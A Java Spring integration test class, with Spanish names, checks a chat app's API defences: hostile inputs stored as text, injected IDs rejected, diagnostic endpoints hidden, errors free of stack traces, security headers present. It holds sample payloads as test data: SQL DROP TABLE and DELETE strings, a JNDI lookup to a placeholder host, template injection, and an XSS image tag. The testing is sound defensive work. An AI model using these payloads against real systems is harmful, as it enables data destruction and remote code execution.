package com.tizaia.conversaciones;

import static com.tizaia.AyudaPruebas.crearConversacion;
import static com.tizaia.AyudaPruebas.sesion;
import static com.tizaia.AyudaPruebas.subNuevo;
import static org.hamcrest.Matchers.containsString;
import static org.hamcrest.Matchers.not;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.content;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.header;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

import com.tizaia.PruebaIntegracion;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.security.test.web.servlet.request.SecurityMockMvcRequestPostProcessors.OidcLoginRequestPostProcessor;
import org.springframework.test.web.servlet.MockMvc;

@PruebaIntegracion
class SeguridadDeApiTests {
    @Autowired
    private MockMvc mvc;

    @Test
    @DisplayName("CP-35: entradas con inyección SQL, de plantillas o de HTML se guardan como texto y no rompen nada")
    void lasEntradasMaliciosasSeTratanComoTexto() throws Exception {
        OidcLoginRequestPostProcessor yo = sesion(subNuevo());
        String[] ataques = {
            "'; DROP TABLE usuario; --",
            "\" OR \"1\"=\"1",
            "1; DELETE FROM mensaje WHERE 1=1",
            "${jndi:ldap://servidor.invalido/a}",
            "{{7*7}} [[${7*7}]]",
            "<img src=x onerror=alert(1)>",
        };
        for (String ataque : ataques) {
            String id = crearConversacion(mvc, yo, ataque);
            mvc.perform(get("/api/conversaciones/" + id).with(yo)).andExpect(status().isOk())
                    .andExpect(jsonPath("$.mensajes[0].contenido").value(ataque));
        }
        mvc.perform(get("/api/yo").with(yo)).andExpect(status().isOk());
        mvc.perform(get("/api/conversaciones").with(yo)).andExpect(status().isOk())
                .andExpect(jsonPath("$.length()").value(ataques.length));
        mvc.perform(get("/app").with(yo)).andExpect(status().isOk())
                .andExpect(content().string(not(containsString("<img src=x onerror=alert(1)>"))))
                .andExpect(content().string(not(containsString("[[49]]"))));
    }

    @Test
    @DisplayName("CP-35: un identificador con caracteres de inyección en la ruta se trata como inexistente")
    void identificadoresConInyeccionDan404() throws Exception {
        OidcLoginRequestPostProcessor yo = sesion(subNuevo());
        mvc.perform(get("/api/conversaciones/{id}", "1' OR '1'='1").with(yo)).andExpect(status().isNotFound());
        mvc.perform(get("/api/conversaciones/{id}", "x'; DROP TABLE mensaje;--").with(yo))
                .andExpect(status().is4xxClientError());
    }

    @Test
    @DisplayName("CP-37: no hay endpoints de diagnóstico ni consola de base de datos expuestos")
    void sinDiagnosticoNiConsolaDeBd() throws Exception {
        OidcLoginRequestPostProcessor yo = sesion(subNuevo());
        mvc.perform(get("/actuator/health").with(yo)).andExpect(status().isNotFound());
        mvc.perform(get("/actuator/env").with(yo)).andExpect(status().isNotFound());
        mvc.perform(get("/h2-console").with(yo)).andExpect(status().isNotFound());
    }

    @Test
    @DisplayName("CP-37: las respuestas de error no revelan trazas ni nombres internos")
    void losErroresNoFiltranDetalles() throws Exception {
        OidcLoginRequestPostProcessor yo = sesion(subNuevo());
        String cuerpo = mvc.perform(get("/api/conversaciones/no-existe").with(yo)).andExpect(status().isNotFound())
                .andReturn().getResponse().getContentAsString();
        org.assertj.core.api.Assertions.assertThat(cuerpo)
                .doesNotContain("Exception", "com.tizaia", "at org.", "stacktrace", "SQL");
    }

    @Test
    @DisplayName("CP-37: la aplicación envía cabeceras de seguridad básicas")
    void cabecerasDeSeguridad() throws Exception {
        mvc.perform(get("/")).andExpect(status().isOk())
                .andExpect(header().string("X-Content-Type-Options", "nosniff"))
                .andExpect(header().string("X-Frame-Options", "DENY"));
        mvc.perform(get("/api/yo").with(sesion(subNuevo()))).andExpect(header().string("Cache-Control", containsString("no-store")));
    }
}
